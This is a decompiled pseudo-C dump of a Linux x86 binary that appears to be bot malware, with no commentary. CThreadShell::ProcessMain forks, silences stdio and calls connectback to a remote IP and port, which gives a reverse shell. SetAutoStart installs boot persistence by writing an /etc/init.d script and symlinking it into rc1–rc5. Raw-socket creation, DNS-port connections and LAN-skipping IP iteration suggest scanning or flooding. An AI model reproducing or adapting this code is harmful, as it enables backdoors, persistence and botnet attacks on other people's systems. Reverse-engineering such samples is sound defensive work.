// ---- ProcessMain @ 080883fc ----

/* CThreadShell::ProcessMain() */

void __thiscall CThreadShell::ProcessMain(CThreadShell *this)

{
  ushort uVar1;
  char *pcVar2;
  CUtility local_14 [4];
  __pid_t local_10;
  int local_c;
  
  CUtility::IP2String(local_14,*(uint *)(this + 0x38));
  local_10 = fork();
  if (local_10 < 0) {
                    /* try { // try from 08088434 to 080884ee has its CatchHandler @ 080884f4 */
    CManager::RecycleShell(*(CThreadShell **)(this + 0x34));
  }
  else {
    if (local_10 == 0) {
      local_c = open("/dev/null",2);
      dup2(local_c,0);
      dup2(local_c,1);
      dup2(local_c,2);
      close(local_c);
      uVar1 = *(ushort *)(this + 0x3c);
      pcVar2 = (char *)std::string::c_str((string *)local_14);
      connectback(pcVar2,uVar1);
    }
    else {
      waitpid(local_10,(int *)0x0,0);
    }
    CManager::RecycleShell(*(CThreadShell **)(this + 0x34));
  }
  std::string::~string((string *)local_14);
  return;
}

// ---- CloseSocket @ 080887be ----

/* CThreadTns::CloseSocket() */

undefined4 __thiscall CThreadTns::CloseSocket(CThreadTns *this)

{
  if (0 < *(int *)(this + 0x34)) {
    CNetBase::Close(*(int *)(this + 0x34));
    *(undefined4 *)(this + 0x34) = 0;
  }
  return 0;
}

// ---- Connect @ 080887f2 ----

/* CThreadTns::Connect() */

undefined4 __thiscall CThreadTns::Connect(CThreadTns *this)

{
  undefined4 uVar1;
  byte *pbVar2;
  char *pcVar3;
  int iVar4;
  byte *pbVar5;
  bool bVar6;
  bool bVar7;
  undefined4 local_20;
  int local_14;
  int local_10;
  
  local_14 = 0;
  uVar1 = CNetBase::CreateSocket(6);
  *(undefined4 *)(this + 0x34) = uVar1;
  if (*(int *)(this + 0x34) < 1) {
    local_20 = 0xffffffff;
  }
  else {
    pbVar2 = (byte *)std::string::c_str((string *)(this + 0x3c));
    bVar6 = (undefined1 *)0xffffffef < &stack0xffffffc4;
    bVar7 = &stack0x00000000 == (undefined1 *)0x2c;
    iVar4 = 10;
    pbVar5 = &DAT_081058aa;
    do {
      if (iVar4 == 0) break;
      iVar4 = iVar4 + -1;
      bVar6 = *pbVar5 < *pbVar2;
      bVar7 = *pbVar5 == *pbVar2;
      pbVar5 = pbVar5 + 1;
      pbVar2 = pbVar2 + 1;
    } while (bVar7);
    if ((!bVar6 && !bVar7) == bVar6) {
      CloseSocket(this);
      local_20 = 0xffffffff;
    }
    else {
      pcVar3 = (char *)std::string::c_str((string *)(this + 0x3c));
      local_10 = CNetBase::Connect(&local_14,*(int *)(this + 0x34),pcVar3,0x35,10000);
      if (local_10 == 0) {
        CNetBase::SetBlock(*(int *)(this + 0x34),true);
        local_20 = 0;
      }
      else {
        CloseSocket(this);
        local_20 = 0xffffffff;
      }
    }
  }
  return local_20;
}

// ---- SendTo @ 0808d1be ----

/* CNetBase::SendTo(int, void*, int, unsigned int, unsigned short) */

ssize_t CNetBase::SendTo(int param_1,void *param_2,int param_3,uint param_4,ushort param_5)

{
  uint16_t uVar1;
  int *piVar2;
  ssize_t local_30;
  sockaddr local_1c;
  ssize_t local_c;
  
  local_1c.sa_data[6] = '\0';
  local_1c.sa_data[7] = '\0';
  local_1c.sa_data[8] = '\0';
  local_1c.sa_data[9] = '\0';
  local_1c.sa_data[10] = '\0';
  local_1c.sa_data[0xb] = '\0';
  local_1c.sa_data[0xc] = '\0';
  local_1c.sa_data[0xd] = '\0';
  local_1c.sa_family = 2;
  local_1c.sa_data[0] = '\0';
  local_1c.sa_data[1] = '\0';
  local_1c.sa_data._2_4_ = param_4;
  uVar1 = htons(param_5);
  local_1c.sa_data._0_2_ = uVar1;
  local_30 = sendto(param_1,param_2,param_3,0,&local_1c,0x10);
  if (local_30 == -1) {
    local_c = local_30;
    piVar2 = __errno_location();
    local_30 = -*piVar2;
  }
  return local_30;
}

// ---- RecvFrom @ 0808d240 ----

/* CNetBase::RecvFrom(int, void*, int, unsigned int, unsigned short) */

int CNetBase::RecvFrom(int param_1,void *param_2,int param_3,uint param_4,ushort param_5)

{
  uint16_t uVar1;
  int *piVar2;
  socklen_t local_24;
  sockaddr local_20;
  int local_10;
  
  local_20.sa_data[6] = '\0';
  local_20.sa_data[7] = '\0';
  local_20.sa_data[8] = '\0';
  local_20.sa_data[9] = '\0';
  local_20.sa_data[10] = '\0';
  local_20.sa_data[0xb] = '\0';
  local_20.sa_data[0xc] = '\0';
  local_20.sa_data[0xd] = '\0';
  local_20.sa_data[2] = '\0';
  local_20.sa_data[3] = '\0';
  local_20.sa_data[4] = '\0';
  local_20.sa_data[5] = '\0';
  local_20.sa_family = 2;
  local_20.sa_data[0] = '\0';
  local_20.sa_data[1] = '\0';
  local_24 = 0x10;
  local_10 = recvfrom(param_1,param_2,param_3,0,&local_20,&local_24);
  if (local_20.sa_data._2_4_ == param_4) {
    uVar1 = htons(local_20.sa_data._0_2_);
    if (param_5 == uVar1) {
      if (local_10 == -1) {
        piVar2 = __errno_location();
        return -*piVar2;
      }
      return local_10;
    }
  }
  return -1;
}

// ---- CreateSocket @ 0808d2f0 ----

/* CNetBase::CreateSocket(int) */

int CNetBase::CreateSocket(int param_1)

{
  int *piVar1;
  int local_28;
  undefined4 local_18;
  undefined4 local_14;
  undefined4 local_10;
  int local_c;
  int local_8;
  
  if (param_1 == 6) {
    local_c = 1;
  }
  else {
    if (param_1 != 0x11) {
      return 0;
    }
    local_c = 2;
  }
  local_8 = socket(2,local_c,0);
  if (local_8 == -1) {
    piVar1 = __errno_location();
    local_28 = -*piVar1;
  }
  else {
    if (0 < local_8) {
      local_10 = 1;
      setsockopt(local_8,1,2,&local_10,4);
      local_18 = 1;
      local_14 = 0;
      setsockopt(local_8,1,0xd,&local_18,8);
    }
    local_28 = local_8;
  }
  return local_28;
}

// ---- CreateRawSocket @ 0808d506 ----

/* CNetBase::CreateRawSocket(int) */

int CNetBase::CreateRawSocket(int param_1)

{
  int *piVar1;
  undefined4 local_18;
  
  local_18 = socket(2,3,param_1);
  if (local_18 == -1) {
    piVar1 = __errno_location();
    local_18 = -*piVar1;
  }
  else {
    SetSendTimeOut(local_18,1000);
    SetSendBufSize(local_18,0x100000);
    SetHdrIncl(local_18,0);
  }
  return local_18;
}

// ---- Connect @ 0808d782 ----

/* CNetBase::Connect(int, char const*, unsigned short) */

int CNetBase::Connect(int param_1,char *param_2,ushort param_3)

{
  int *piVar1;
  int local_2c;
  sockaddr local_1c;
  int local_c;
  int local_8;
  
  local_1c.sa_family = 2;
  local_1c.sa_data._2_4_ = inet_addr(param_2);
  local_1c.sa_data._0_2_ = htons(param_3);
  local_c = 0;
  local_8 = 0;
  do {
    local_8 = local_8 + 1;
    connect(param_1,&local_1c,0x10);
    piVar1 = __errno_location();
    if (*piVar1 != 4) break;
  } while (local_8 < sm_iRetryTimes);
  if (local_c == -1) {
    piVar1 = __errno_location();
    local_2c = -*piVar1;
  }
  else {
    local_2c = local_c;
  }
  return local_2c;
}

// ---- Connect @ 0808d818 ----

/* CNetBase::Connect(int, unsigned int, unsigned short) */

int CNetBase::Connect(int param_1,uint param_2,ushort param_3)

{
  int *piVar1;
  int local_2c;
  sockaddr local_1c;
  int local_c;
  int local_8;
  
  local_1c.sa_family = 2;
  local_1c.sa_data._2_4_ = param_2;
  local_1c.sa_data._0_2_ = htons(param_3);
  local_c = 0;
  local_8 = 0;
  do {
    local_8 = local_8 + 1;
    connect(param_1,&local_1c,0x10);
    piVar1 = __errno_location();
    if (*piVar1 != 4) break;
  } while (local_8 < sm_iRetryTimes);
  if (local_c == -1) {
    piVar1 = __errno_location();
    local_2c = -*piVar1;
  }
  else {
    local_2c = local_c;
  }
  return local_2c;
}

// ---- Connect @ 0808dddc ----

/* CNetBase::Connect(int*, int, unsigned int, unsigned short, int) */

undefined4 CNetBase::Connect(int *param_1,int param_2,uint param_3,ushort param_4,int param_5)

{
  int iVar1;
  undefined4 local_1c;
  
  if (param_1 == (int *)0x0) {
    local_1c = 0xfffffffe;
  }
  else {
    iVar1 = SetBlock(param_2,false);
    if (iVar1 == 0) {
      iVar1 = Connect(param_2,param_3,param_4);
      if (iVar1 != 0) {
        if ((iVar1 != -0xb) && (iVar1 != -0x73)) {
          *param_1 = iVar1;
          return 0xffffffff;
        }
        iVar1 = WaitSend(param_2,param_5);
        if (iVar1 < 1) {
          *param_1 = iVar1;
          return 0xffffffff;
        }
      }
      iVar1 = SetBlock(param_2,true);
      if (iVar1 == 0) {
        local_1c = 0;
      }
      else {
        *param_1 = iVar1;
        local_1c = 0xffffffff;
      }
    }
    else {
      *param_1 = iVar1;
      local_1c = 0xffffffff;
    }
  }
  return local_1c;
}

// ---- Connect @ 0808def0 ----

/* CNetBase::Connect(int*, int, char const*, unsigned short, int) */

undefined4 CNetBase::Connect(int *param_1,int param_2,char *param_3,ushort param_4,int param_5)

{
  int iVar1;
  undefined4 local_1c;
  
  if (param_1 == (int *)0x0) {
    local_1c = 0xfffffffe;
  }
  else {
    iVar1 = SetBlock(param_2,false);
    if (iVar1 == 0) {
      iVar1 = Connect(param_2,param_3,param_4);
      if (iVar1 != 0) {
        if ((iVar1 != -0xb) && (iVar1 != -0x73)) {
          *param_1 = iVar1;
          return 0xffffffff;
        }
        iVar1 = WaitSend(param_2,param_5);
        if (iVar1 < 1) {
          *param_1 = iVar1;
          return 0xffffffff;
        }
      }
      iVar1 = SetBlock(param_2,true);
      if (iVar1 == 0) {
        local_1c = 0;
      }
      else {
        *param_1 = iVar1;
        local_1c = 0xffffffff;
      }
    }
    else {
      *param_1 = iVar1;
      local_1c = 0xffffffff;
    }
  }
  return local_1c;
}

// ---- WaitBoth @ 0808e17a ----

/* CNetBase::WaitBoth(int, int) */

int CNetBase::WaitBoth(int param_1,int param_2)

{
  byte *pbVar1;
  int *piVar2;
  int iVar3;
  __fd_mask *p_Var4;
  int local_ac;
  fd_set local_a4;
  timeval local_24;
  int local_1c;
  int local_18;
  int local_14;
  int local_10;
  __fd_mask *local_c;
  
  local_1c = param_1 + 1;
  local_24.tv_usec = (param_2 % 1000) * 1000;
  local_24.tv_sec = param_2 / 1000;
  iVar3 = 0x20;
  p_Var4 = local_a4.fds_bits;
  for (; iVar3 != 0; iVar3 = iVar3 + -1) {
    *p_Var4 = 0;
    p_Var4 = p_Var4 + 1;
  }
  local_10 = iVar3;
  local_c = p_Var4;
  pbVar1 = (byte *)((int)local_a4.fds_bits +
                   ((int)(param_1 & 0x1fU) >> 3) + ((uint)param_1 >> 5) * 4);
  *pbVar1 = *pbVar1 | '\x01' << (param_1 & 7U);
  local_18 = 0;
  local_14 = 0;
  do {
    local_14 = local_14 + 1;
    if (param_2 == -1) {
      local_18 = select(local_1c,&local_a4,&local_a4,(fd_set *)0x0,(timeval *)0x0);
    }
    else {
      local_18 = select(local_1c,&local_a4,&local_a4,(fd_set *)0x0,&local_24);
    }
    piVar2 = __errno_location();
  } while ((*piVar2 == 4) && (local_14 < sm_iRetryTimes));
  if (local_18 == -1) {
    piVar2 = __errno_location();
    local_ac = -*piVar2;
  }
  else {
    local_ac = local_18;
  }
  return local_ac;
}

// ---- HttpStr2Int @ 0808e846 ----

/* CUtility::HttpStr2Int(char const*) */

int CUtility::HttpStr2Int(char *param_1)

{
  int iVar1;
  int local_1c;
  int local_10;
  int local_c;
  
  if ((param_1 == (char *)0x0) || (*param_1 == '\0')) {
    local_1c = 0;
  }
  else {
    local_c = 0;
    if ((*param_1 == '0') && ((param_1[1] == 'x' || (param_1[1] == 'X')))) {
      local_10 = 2;
    }
    else {
      local_10 = 0;
    }
    for (; ((('/' < param_1[local_10] && (param_1[local_10] < ':')) ||
            (('`' < param_1[local_10] && (param_1[local_10] < '{')))) ||
           (('@' < param_1[local_10] && (param_1[local_10] < '[')))); local_10 = local_10 + 1) {
      iVar1 = tolower((int)param_1[local_10]);
      if (iVar1 < 0x3a) {
        iVar1 = tolower((int)param_1[local_10]);
        local_c = local_c * 0x10 + iVar1 + -0x30;
      }
      else {
        iVar1 = tolower((int)param_1[local_10]);
        local_c = local_c * 0x10 + iVar1 + -0x57;
      }
    }
    local_1c = local_c;
  }
  return local_1c;
}

// ---- IsRoot @ 0808eaf4 ----

/* CUtility::IsRoot() */

bool CUtility::IsRoot(void)

{
  __uid_t _Var1;
  
  _Var1 = getuid();
  return _Var1 == 0;
}

// ---- IpIsLan @ 0808ebc6 ----

/* CUtility::IpIsLan(unsigned int) */

undefined1 CUtility::IpIsLan(uint param_1)

{
  bool bVar1;
  in_addr_t iVar2;
  int iVar3;
  
  if (param_1 == 0) {
    return 1;
  }
  iVar2 = inet_addr("10.0.0.0");
  iVar3 = IpCompare(param_1,iVar2);
  if (iVar3 < 0) {
    iVar2 = inet_addr("10.255.255.255");
    iVar3 = IpCompare(param_1,iVar2);
    if (iVar3 < 1) goto LAB_0808ec2a;
    bVar1 = true;
  }
  else {
LAB_0808ec2a:
    bVar1 = false;
  }
  if (bVar1) {
    return 1;
  }
  iVar2 = inet_addr("127.0.0.0");
  iVar3 = IpCompare(param_1,iVar2);
  if (iVar3 < 0) {
    iVar2 = inet_addr("127.255.255.255");
    iVar3 = IpCompare(param_1,iVar2);
    if (iVar3 < 1) goto LAB_0808ec8d;
    bVar1 = true;
  }
  else {
LAB_0808ec8d:
    bVar1 = false;
  }
  if (bVar1) {
    return 1;
  }
  iVar2 = inet_addr("172.16.0.0");
  iVar3 = IpCompare(param_1,iVar2);
  if (iVar3 < 0) {
    iVar2 = inet_addr("172.31.255.255");
    iVar3 = IpCompare(param_1,iVar2);
    if (0 < iVar3) {
      bVar1 = true;
      goto LAB_0808ecf4;
    }
  }
  bVar1 = false;
LAB_0808ecf4:
  if (bVar1) {
    return 1;
  }
  iVar2 = inet_addr("192.168.0.0");
  iVar3 = IpCompare(param_1,iVar2);
  if (iVar3 < 0) {
    iVar2 = inet_addr("192.168.255.255");
    iVar3 = IpCompare(param_1,iVar2);
    if (0 < iVar3) {
      return 1;
    }
  }
  return 0;
}

// ---- IpPlus @ 0808edb4 ----

/* CUtility::IpPlus(unsigned int, int) */

uint32_t CUtility::IpPlus(uint param_1,int param_2)

{
  in_addr_t iVar1;
  uint uVar2;
  int iVar3;
  uint32_t uVar4;
  uint32_t local_18;
  
  iVar1 = inet_addr("255.0.0.0");
  uVar2 = IpMinus(iVar1,param_2);
  iVar3 = IpCompare(uVar2,param_1);
  if (iVar3 < 0) {
    uVar4 = htonl(param_1);
    local_18 = htonl(uVar4 + param_2);
  }
  else {
    local_18 = inet_addr("254.255.255.254");
  }
  return local_18;
}

// ---- IpSkipLan @ 0808ee86 ----

/* CUtility::IpSkipLan(unsigned int, bool, bool) */

uint CUtility::IpSkipLan(uint param_1,bool param_2,bool param_3)

{
  bool bVar1;
  in_addr_t iVar2;
  int iVar3;
  uint local_20;
  uint local_c;
  uint local_8;
  
  iVar2 = inet_addr("10.0.0.0");
  iVar3 = IpCompare(param_1,iVar2);
  if (iVar3 < 0) {
    iVar2 = inet_addr("10.255.255.255");
    iVar3 = IpCompare(param_1,iVar2);
    if (iVar3 < 1) goto LAB_0808eee4;
    bVar1 = true;
  }
  else {
LAB_0808eee4:
    bVar1 = false;
  }
  if (bVar1) {
    local_c = inet_addr("10.0.0.0");
    local_8 = inet_addr("10.255.255.255");
    goto LAB_0808f0a5;
  }
  iVar2 = inet_addr("127.0.0.0");
  iVar3 = IpCompare(param_1,iVar2);
  if (iVar3 < 0) {
    iVar2 = inet_addr("127.255.255.255");
    iVar3 = IpCompare(param_1,iVar2);
    if (iVar3 < 1) goto LAB_0808ef66;
    bVar1 = true;
  }
  else {
LAB_0808ef66:
    bVar1 = false;
  }
  if (bVar1) {
    local_c = inet_addr("127.0.0.0");
    local_8 = inet_addr("127.255.255.255");
    goto LAB_0808f0a5;
  }
  iVar2 = inet_addr("172.16.0.0");
  iVar3 = IpCompare(param_1,iVar2);
  if (iVar3 < 0) {
    iVar2 = inet_addr("172.31.255.255");
    iVar3 = IpCompare(param_1,iVar2);
    if (iVar3 < 1) goto LAB_0808efe8;
    bVar1 = true;
  }
  else {
LAB_0808efe8:
    bVar1 = false;
  }
  if (bVar1) {
    local_c = inet_addr("172.16.0.0");
    local_8 = inet_addr("172.31.255.255");
    goto LAB_0808f0a5;
  }
  iVar2 = inet_addr("192.168.0.0");
  iVar3 = IpCompare(param_1,iVar2);
  if (iVar3 < 0) {
    iVar2 = inet_addr("192.168.255.255");
    iVar3 = IpCompare(param_1,iVar2);
    if (iVar3 < 1) goto LAB_0808f06a;
    bVar1 = true;
  }
  else {
LAB_0808f06a:
    bVar1 = false;
  }
  if (!bVar1) {
    return param_1;
  }
  local_c = inet_addr("192.168.0.0");
  local_8 = inet_addr("192.168.255.255");
LAB_0808f0a5:
  if (param_2) {
    if (param_3) {
      local_20 = IpPlus(local_8,2);
    }
    else {
      local_20 = IpMinus(local_c,2);
    }
  }
  else if (param_3) {
    local_20 = IpMinus(local_c,2);
  }
  else {
    local_20 = IpPlus(local_8,2);
  }
  return local_20;
}

// ---- GetParentPath @ 0808f5b2 ----

/* CUtility::GetParentPath() */

CUtility * __thiscall CUtility::GetParentPath(CUtility *this)

{
  __pid_t _Var1;
  char local_209 [256];
  char local_109 [256];
  allocator<char> local_9;
  
  memcpy(local_109,GetParentPath()::C_92,0x100);
  _Var1 = getppid();
  sprintf(local_109,"/proc/%d/exe",_Var1);
  memcpy(local_209,GetParentPath()::C_93,0x100);
  readlink(local_109,local_209,0xff);
  std::allocator<char>::allocator();
                    /* try { // try from 0808f654 to 0808f658 has its CatchHandler @ 0808f65e */
  std::string::string((string *)this,local_209,&local_9);
  std::allocator<char>::~allocator(&local_9);
  return this;
}

// ---- GetModuleFullPath @ 0809028c ----

/* CUtility::GetModuleFullPath(std::string&) */

ssize_t CUtility::GetModuleFullPath(string *param_1)

{
  bool bVar1;
  uint __n;
  ssize_t sVar2;
  __pid_t _Var3;
  char *pcVar4;
  void *__s;
  size_t __len;
  char *__path;
  vector<char,std::allocator<char>> local_34 [12];
  vector<char,std::allocator<char>> local_28 [15];
  allocator<char> local_19;
  uint local_18;
  uint local_14;
  ssize_t local_10;
  
  local_18 = 0x400;
  local_14 = 0x400;
  local_10 = 0;
  std::allocator<char>::allocator();
  std::vector<char,std::allocator<char>>::vector(local_28,&local_19);
  std::allocator<char>::~allocator(&local_19);
                    /* try { // try from 080902e5 to 080902e9 has its CatchHandler @ 08090427 */
  std::vector<char,std::allocator<char>>::vector(local_34,local_18);
  _Var3 = getpid();
  pcVar4 = (char *)std::vector<char,std::allocator<char>>::operator[](local_34,0);
  sprintf(pcVar4,"/proc/%d/exe",_Var3);
  do {
    local_14 = local_18;
                    /* try { // try from 08090328 to 080903f2 has its CatchHandler @ 0809040d */
    std::vector<char,std::allocator<char>>::resize(local_28,local_18);
    __n = local_14;
    __s = (void *)std::vector<char,std::allocator<char>>::operator[](local_28,0);
    memset(__s,0,__n);
    __len = std::vector<char,std::allocator<char>>::size();
    pcVar4 = (char *)std::vector<char,std::allocator<char>>::operator[](local_28,0);
    __path = (char *)std::vector<char,std::allocator<char>>::operator[](local_34,0);
    local_10 = readlink(__path,pcVar4,__len);
    local_18 = local_18 << 1;
    pcVar4 = (char *)std::vector<char,std::allocator<char>>::operator[](local_28,local_14 - 1);
    if ((*pcVar4 == '\0') || (0xffff < (int)local_14)) {
      bVar1 = false;
    }
    else {
      bVar1 = true;
    }
  } while (bVar1);
  pcVar4 = (char *)std::vector<char,std::allocator<char>>::operator[](local_28,0);
  std::string::operator=(param_1,pcVar4);
  sVar2 = local_10;
                    /* try { // try from 08090403 to 08090407 has its CatchHandler @ 08090427 */
  std::vector<char,std::allocator<char>>::~vector(local_34);
  std::vector<char,std::allocator<char>>::~vector(local_28);
  return sVar2;
}

// ---- SetAutoStart @ 08090464 ----

/* CUtility::SetAutoStart(char const*, int) */

undefined4 CUtility::SetAutoStart(char *param_1,int param_2)

{
  char cVar1;
  char *pcVar2;
  undefined4 uVar3;
  int iVar4;
  uint uVar5;
  undefined4 local_330;
  char local_324 [256];
  char local_224 [256];
  char local_124 [256];
  string local_24 [4];
  string local_20 [4];
  string local_1c [7];
  allocator<char> local_15;
  int local_14;
  int local_10;
  
  std::string::string(local_20);
                    /* try { // try from 08090485 to 080904bb has its CatchHandler @ 08090734 */
  GetModuleFullPath(local_20);
  cVar1 = std::string::empty(local_20);
  if (cVar1 == '\0') {
    Sleep(1000);
    std::allocator<char>::allocator();
                    /* try { // try from 080904de to 080904e2 has its CatchHandler @ 08090532 */
    std::string::string(local_1c,"/etc/init.d/",&local_15);
                    /* try { // try from 080904f4 to 080904f8 has its CatchHandler @ 080904fe */
    std::operator+(local_24,(char *)local_1c);
                    /* try { // try from 08090528 to 0809052c has its CatchHandler @ 08090532 */
    std::string::~string(local_1c);
    std::allocator<char>::~allocator(&local_15);
                    /* try { // try from 0809056e to 080906e1 has its CatchHandler @ 08090700 */
    pcVar2 = (char *)std::string::c_str(local_24);
    local_14 = open(pcVar2,0x242,0x1ed);
    if (local_14 < 1) {
      local_330 = 0;
    }
    else {
      memcpy(local_124,SetAutoStart(char_const*,int)::C_112,0x100);
      uVar3 = std::string::c_str(local_20);
      sprintf(local_124,"#!/bin/bash\n%s\n",uVar3);
      uVar5 = 0xffffffff;
      pcVar2 = local_124;
      do {
        if (uVar5 == 0) break;
        uVar5 = uVar5 - 1;
        cVar1 = *pcVar2;
        pcVar2 = pcVar2 + 1;
      } while (cVar1 != '\0');
      write(local_14,local_124,~uVar5 - 1);
      close(local_14);
      for (local_10 = 0; local_10 < 5; local_10 = local_10 + 1) {
        memcpy(local_224,SetAutoStart(char_const*,int)::C_113,0x100);
        memcpy(local_324,SetAutoStart(char_const*,int)::C_114,0x100);
        sprintf(local_324,"/etc/rc%d.d/S%d%s",local_10 + 1,param_2,param_1);
        iVar4 = access(local_324,0);
        if (iVar4 != 0) {
          sprintf(local_224,"ln -s /etc/init.d/%s %s",param_1,local_324);
          system(local_224);
        }
      }
      local_330 = 1;
    }
                    /* try { // try from 0809072a to 0809072e has its CatchHandler @ 08090734 */
    std::string::~string(local_24);
  }
  else {
    local_330 = 0;
  }
  std::string::~string(local_20);
  return local_330;
}

// ---- __pthread_register_cancel @ 08092cb8 ----

void __regparm3 __pthread_register_cancel(__pthread_unwind_buf_t *__buf)

{
  int in_GS_OFFSET;
  
  __buf->__pad[0] = *(void **)(in_GS_OFFSET + 0x54);
  __buf->__pad[1] = *(void **)(in_GS_OFFSET + 0x50);
  *(__pthread_unwind_buf_t **)(in_GS_OFFSET + 0x54) = __buf;
  return;
}

// ---- __pthread_unregister_cancel @ 08092cd8 ----

void __regparm3 __pthread_unregister_cancel(__pthread_unwind_buf_t *__buf)

{
  int in_GS_OFFSET;
  
  *(void **)(in_GS_OFFSET + 0x54) = __buf->__pad[0];
  return;
}

// ---- connect @ 080932f0 ----

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  code *pcVar1;
  uint uVar2;
  int in_GS_OFFSET;
  
  if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
    pcVar1 = (code *)swi(0x80);
    uVar2 = (*pcVar1)();
    if (uVar2 < 0xffffff83) {
      return uVar2;
    }
  }
  else {
    __pthread_enable_asynccancel();
    pcVar1 = (code *)swi(0x80);
    uVar2 = (*pcVar1)();
    __pthread_disable_asynccancel();
    if (uVar2 < 0xffffff83) {
      return uVar2;
    }
  }
  *(uint *)(in_GS_OFFSET + -0x18) = -uVar2;
  return -1;
}

// ---- recvfrom @ 080933b0 ----

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  code *pcVar1;
  uint uVar2;
  int in_GS_OFFSET;
  
  if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
    pcVar1 = (code *)swi(0x80);
    uVar2 = (*pcVar1)();
    if (uVar2 < 0xffffff83) {
      return uVar2;
    }
  }
  else {
    __pthread_enable_asynccancel();
    pcVar1 = (code *)swi(0x80);
    uVar2 = (*pcVar1)();
    __pthread_disable_asynccancel();
    if (uVar2 < 0xffffff83) {
      return uVar2;
    }
  }
  *(uint *)(in_GS_OFFSET + -0x18) = -uVar2;
  return -1;
}

// ---- sendto @ 08093470 ----

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  code *pcVar1;
  uint uVar2;
  int in_GS_OFFSET;
  
  if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
    pcVar1 = (code *)swi(0x80);
    uVar2 = (*pcVar1)();
    if (uVar2 < 0xffffff83) {
      return uVar2;
    }
  }
  else {
    __pthread_enable_asynccancel();
    pcVar1 = (code *)swi(0x80);
    uVar2 = (*pcVar1)();
    __pthread_disable_asynccancel();
    if (uVar2 < 0xffffff83) {
      return uVar2;
    }
  }
  *(uint *)(in_GS_OFFSET + -0x18) = -uVar2;
  return -1;
}

// ---- fork @ 080935c8 ----
__pid_t fork(void)

{
  __pid_t _Var1;
  
  _Var1 = __libc_fork();
  return _Var1;
}

// ---- __register_frame_info_bases @ 080a7d64 ----

void __register_frame_info_bases
               (int *param_1,undefined4 *param_2,undefined4 param_3,undefined4 param_4)

{
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    *param_2 = 0xffffffff;
    param_2[1] = param_3;
    param_2[2] = param_4;
    param_2[3] = param_1;
    param_2[4] = 0;
    *(ushort *)(param_2 + 4) = *(ushort *)(param_2 + 4) | 0x7f8;
    if (PTR_pthread_cancel_081316a4 != (undefined *)0x0) {
      pthread_mutex_lock((pthread_mutex_t *)object_mutex);
      param_2[5] = unseen_objects;
      unseen_objects = param_2;
      pthread_mutex_unlock((pthread_mutex_t *)object_mutex);
      return;
    }
    param_2[5] = unseen_objects;
    unseen_objects = param_2;
  }
  return;
}

// ---- __register_frame_info @ 080a7e1c ----

void __register_frame_info(undefined4 param_1,undefined4 param_2)

{
  __register_frame_info_bases(param_1,param_2,0,0);
  return;
}

// ---- __register_frame @ 080a7e38 ----

void __register_frame(int *param_1)

{
  void *pvVar1;
  
  if (*param_1 != 0) {
    pvVar1 = malloc(0x18);
    __register_frame_info(param_1,pvVar1);
  }
  return;
}

// ---- __register_frame_info_table_bases @ 080a7e70 ----

void __register_frame_info_table_bases
               (undefined4 param_1,undefined4 *param_2,undefined4 param_3,undefined4 param_4)

{
  bool bVar1;
  
  *param_2 = 0xffffffff;
  param_2[1] = param_3;
  param_2[2] = param_4;
  param_2[3] = param_1;
  param_2[4] = 0;
  *(byte *)(param_2 + 4) = *(byte *)(param_2 + 4) | 2;
  *(ushort *)(param_2 + 4) = *(ushort *)(param_2 + 4) | 0x7f8;
  bVar1 = PTR_pthread_cancel_081316a4 != (undefined *)0x0;
  if (bVar1) {
    pthread_mutex_lock((pthread_mutex_t *)object_mutex);
  }
  param_2[5] = unseen_objects;
  unseen_objects = param_2;
  if (bVar1) {
    pthread_mutex_unlock((pthread_mutex_t *)object_mutex);
  }
  return;
}

// ---- __register_frame_info_table @ 080a7f04 ----

void __register_frame_info_table(undefined4 param_1,undefined4 param_2)

{
  __register_frame_info_table_bases(param_1,param_2,0,0);
  return;
}

// ---- __register_frame_table @ 080a7f20 ----

void __register_frame_table(undefined4 param_1)

{
  void *pvVar1;
  
  pvVar1 = malloc(0x18);
  __register_frame_info_table(param_1,pvVar1);
  return;
}

// ---- __deregister_frame_info_bases @ 080a7f50 ----

int __deregister_frame_info_bases(int *param_1)

{
  int *__ptr;
  undefined4 *puVar1;
  int iVar2;
  bool bVar3;
  
  if ((param_1 == (int *)0x0) || (*param_1 == 0)) {
    return 0;
  }
  bVar3 = PTR_pthread_cancel_081316a4 != (undefined *)0x0;
  if (bVar3) {
    pthread_mutex_lock((pthread_mutex_t *)object_mutex);
  }
  if (unseen_objects == 0) {
LAB_080a7fdd:
    if (seen_objects != 0) {
      puVar1 = &seen_objects;
      iVar2 = seen_objects;
      do {
        if ((*(byte *)(iVar2 + 0x10) & 1) == 0) {
          if (param_1 == *(int **)(iVar2 + 0xc)) {
            *puVar1 = *(undefined4 *)(iVar2 + 0x14);
            goto LAB_080a7fb8;
          }
        }
        else {
          __ptr = *(int **)(iVar2 + 0xc);
          if (param_1 == (int *)*__ptr) {
            *puVar1 = *(undefined4 *)(iVar2 + 0x14);
            free(__ptr);
            goto LAB_080a7fb8;
          }
        }
        puVar1 = (undefined4 *)(iVar2 + 0x14);
        iVar2 = *(int *)(iVar2 + 0x14);
      } while (iVar2 != 0);
    }
    if (bVar3) {
      pthread_mutex_unlock((pthread_mutex_t *)object_mutex);
      abort();
    }
    abort();
  }
  iVar2 = unseen_objects;
  if (param_1 == *(int **)(unseen_objects + 0xc)) {
    puVar1 = &unseen_objects;
  }
  else {
    do {
      puVar1 = (undefined4 *)(iVar2 + 0x14);
      iVar2 = *(int *)(iVar2 + 0x14);
      if (iVar2 == 0) goto LAB_080a7fdd;
    } while (param_1 != *(int **)(iVar2 + 0xc));
  }
  *puVar1 = *(undefined4 *)(iVar2 + 0x14);
LAB_080a7fb8:
  if (bVar3) {
    pthread_mutex_unlock((pthread_mutex_t *)object_mutex);
  }
  return iVar2;
}

// ---- __deregister_frame_info @ 080a8070 ----

void __deregister_frame_info(undefined4 param_1)

{
  __deregister_frame_info_bases(param_1);
  return;
}

// ---- __deregister_frame @ 080a8080 ----

void __deregister_frame(int *param_1)

{
  void *__ptr;
  
  if (*param_1 == 0) {
    return;
  }
  __ptr = (void *)__deregister_frame_info(param_1);
  free(__ptr);
  return;
}

// ---- __libc_start_main @ 080a93f0 ----
undefined4
__libc_start_main(code *param_1,int param_2,int param_3,code *param_4,int param_5,int param_6,
                 undefined4 param_7)

{
  uint uVar1;
  char cVar2;
  int iVar3;
  undefined4 uVar4;
